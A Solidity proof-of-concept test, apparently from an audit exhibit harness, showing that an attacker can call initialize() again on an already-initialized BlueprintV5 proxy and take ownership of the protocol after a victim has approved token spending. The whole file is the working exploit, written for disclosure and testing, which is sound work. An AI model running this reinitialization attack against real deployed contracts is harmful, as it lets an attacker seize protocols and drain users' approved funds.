// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9014_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim approves BlueprintV5 for ERC20 spending (normal payWithERC20 setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker attempts to reinitialize the already-initialized proxy
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize failed");

        // Harmful outcome: attacker now owns the protocol
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
